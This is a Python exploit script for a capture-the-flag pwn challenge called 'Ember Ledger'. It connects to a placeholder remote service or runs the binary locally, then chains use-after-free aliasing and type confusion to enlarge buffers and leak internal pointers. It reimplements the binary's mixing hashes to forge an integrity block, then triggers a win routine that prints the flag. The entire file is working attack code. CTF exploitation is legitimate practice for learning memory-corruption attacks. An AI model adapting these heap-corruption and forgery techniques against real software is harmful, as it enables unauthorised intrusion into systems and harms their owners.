#!/usr/bin/env python3
# 余烬账簿 / Ember Ledger - exploit
import os, re, sys, time, ssl, socket, struct, subprocess, select

HOST = "xxxx"
PORT = 9999
M = (1 << 64) - 1


def rol(x, n):
    n %= 64
    return ((x << n) | (x >> (64 - n))) & M if n else (x & M)


def splitmix(x):
    x &= M
    x ^= x >> 30
    x = (x * 0xbf58476d1ce4e5b9) & M
    x ^= x >> 27
    x = (x * 0x94d049bb133111eb) & M
    x ^= x >> 31
    return x & M


def hash19fc(rdi, rsi, rdx):
    """Reimplementation of the binary's 4096-round mixing function."""
    rax = rsi & M
    r9 = rdx & M
    r8 = 0xd1b54a32d192ed03
    state = rdi & M
    for i in range(0x1000):
        t = rol((i ^ rax) & M, (i % 31) + 1)
        t = (t + r9 + state) & M
        t ^= t >> 27
        t = (t * 0x9e3779b185ebca87) & M
        t = rol(t, 17)
        state = ((rax + 0x94d049bb133111eb) & M) ^ t
        rax ^= (r8 + state) & M
        r8 = (r8 + 0x13198a2e03707344) & M
    return (rol(rax, 29) ^ state) & M


class BaseTube:
    def __init__(self):
        self.buf = b""

    def _recv(self, timeout):
        raise NotImplementedError

    def send(self, data):
        raise NotImplementedError

    def recvuntil(self, delim=b"> ", timeout=20):
        end = time.time() + timeout
        while delim not in self.buf:
            if time.time() > end:
                raise TimeoutError(self.buf)
            self.buf += self._recv(end - time.time())
        i = self.buf.index(delim) + len(delim)
        out, self.buf = self.buf[:i], self.buf[i:]
        return out


class ProcessTube(BaseTube):
    def __init__(self, argv, cwd):
        super().__init__()
        self.p = subprocess.Popen(argv, cwd=cwd, stdin=subprocess.PIPE,
                                  stdout=subprocess.PIPE,
                                  stderr=subprocess.STDOUT, bufsize=0)

    def _recv(self, timeout):
        r, _, _ = select.select([self.p.stdout], [], [], timeout)
        if not r:
            raise TimeoutError("process")
        data = os.read(self.p.stdout.fileno(), 4096)
        if not data:
            raise EOFError
        return data

    def send(self, data):
        self.p.stdin.write(data)
        self.p.stdin.flush()


class SocketTube(BaseTube):
    def __init__(self, host, port, use_ssl=True):
        super().__init__()
        sock = socket.create_connection((host, port), timeout=10)
        if use_ssl:
            ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            sock = ctx.wrap_socket(sock, server_hostname=host)
        self.sock = sock

    def _recv(self, timeout):
        self.sock.settimeout(timeout)
        try:
            data = self.sock.recv(4096)
        except socket.timeout:
            raise TimeoutError("socket")
        if not data:
            raise EOFError
        return data

    def send(self, data):
        self.sock.sendall(data)


def q(x):
    return str(x).encode() + b"\n"


def le64(x):
    return struct.pack("<Q", x & M).hex().encode() + b"\n"


def parse_qword(out, pattern):
    m = re.search(pattern, out)
    if not m:
        raise RuntimeError("unexpected output: %r" % out)
    return int(m.group(1), 16)


def main():
    local = "--local" in sys.argv
    if local:
        tube = ProcessTube(["./ld-linux-x86-64.so.2", "--library-path", ".", "./ledger"],
                           "/tmp/ledger")
    else:
        tube = SocketTube(HOST, PORT, True)

    def op(n, args):
        tube.send(q(n) + b"".join(args))
        return tube.recvuntil(b"> ")

    tube.recvuntil(b"> ")

    # ---------- 1. Prepare UAF aliases, then open the journal ----------
    # record slot 0 -> freed -> reused as journal
    op(1, [q(0), q(0x1111), b"00" * 24 + b"\n"])
    op(2, [q(0)])
    # token slot 0 -> freed -> reused as the active journal token
    op(16, [q(0)])
    op(17, [q(0)])
    # checkpoint slots 0,1,2 -> freed; journal-open will reuse slot 2
    for i, val in enumerate((1, 2, 3)):
        op(11, [q(i), q(val), q(0)])
    for i in range(3):
        op(12, [q(i)])
    assert b"journal opened" in op(7, [])

    # ---------- 2. Type confusion: raise journal & checkpoint capacities ----------
    # stale record[0] now points at the live journal; +0x20 is its capacity
    assert b"audit patch recorded" in op(5, [q(0), q(0x20), q(8), le64(0x2000)])
    # stale checkpoint[2] now points at the live checkpoint; +0x28 mirrors capacity
    assert b"checkpoint patch recorded" in op(14, [q(2), q(0x28), q(8), le64(0x2000)])

    # ---------- 3. Drive checkpoint state to 2 and seal it ----------
    op(13, [q(0)])   # sets c3d0 = 1, c3c8 = 1
    op(13, [q(1)])   # sets c3d8 = 2, c3c8 = 2
    assert b"checkpoint sealed" in op(15, [])

    # ---------- 4. Leak C3E0 from d8c0 via the enlarged journal ----------
    out = op(9, [q(0x8c0)])
    C = parse_qword(out, rb"journal\[[0-9a-fA-F]+\]=([0-9a-fA-F]{16})")

    # ---------- 5. Put C3E0 at d000 and seal the journal ----------
    op(8, [q(0), q(8), le64(C)])
    assert b"journal sealed" in op(10, [])

    # ---------- 6. Leak C3E8 and &d000 through the stale active token ----------
    J = parse_qword(op(18, [q(0), q(0)]), rb"token\[0\] @00=([0-9a-fA-F]{16})")
    P = parse_qword(op(18, [q(0), q(0x10)]), rb"token\[0\] @10=([0-9a-fA-F]{16})")
    print("[+] C3E0 = %016x" % C)
    print("[+] C3E8 = %016x" % J)
    print("[+] &d000 = %016x" % P)

    D800 = P + 0x800
    D880 = D800 + 0x80
    v = J ^ C
    d808 = 0
    X = (D800 >> 12) ^ 0x9e3779b97f4a7c15 ^ d808
    d810 = d808 ^ 0xc9c0b7a4fb455488
    d840 = v ^ 0x517cc1b727220a95
    d848 = splitmix(v ^ 0x7543ab3fa2810246)
    d880 = J ^ D880 ^ 0x6a09e667f3bcc909
    d888 = (rol(d880, 29) + 0x2545f4914f6cdd1d) & M
    Ha = hash19fc(v, D800, X ^ 0x243f6a8885a308d3)
    Hb = hash19fc(Ha ^ D880, C, (D800 >> 4) ^ 0x13198a2e03707344)
    Hc = hash19fc(Ha ^ Hb, J ^ X, (D880 >> 3) ^ 0xa4093822299f31d0)
    tok18 = splitmix(v ^ P ^ 0x3c6ef372fe94f82b)
    print("[+] required amount X = %016x" % X)

    # ---------- 7. Patch token+0x18, create the final record ----------
    assert b"token patch recorded" in op(19, [q(0), q(0x18), q(8), le64(tok18)])
    assert b"record added" in op(1, [q(1), q(X), b"00" * 24 + b"\n"])

    # ---------- 8. Forge the d800..d89f integrity block via journal writes ----------
    block = bytearray(0xa0)
    fields = {0x00: 0x6c65646765722d31, 0x08: d808, 0x10: d810,
              0x18: J, 0x20: C, 0x40: d840, 0x48: d848,
              0x80: d880, 0x88: d888, 0x90: Hb, 0x98: Hc}
    for off, val in fields.items():
        struct.pack_into("<Q", block, off, val & M)
    for start, end in ((0x00, 0x30), (0x30, 0x60), (0x60, 0x90), (0x90, 0xa0)):
        chunk = bytes(block[start:end])
        assert b"journal updated" in op(8, [q(0x800 + start), q(len(chunk)),
                                            chunk.hex().encode() + b"\n"])

    # ---------- 9. Trigger settle; all checks pass and win() prints the flag ----------
    out = op(6, [q(1)])
    text = out.decode("latin1", "replace")
    print(text)
    m = re.search(r"flag\{[^}]+\}", text)
    if m:
        print("[+] FLAG: " + m.group(0))
    else:
        print("[-] flag not found")


if __name__ == "__main__":
    main()
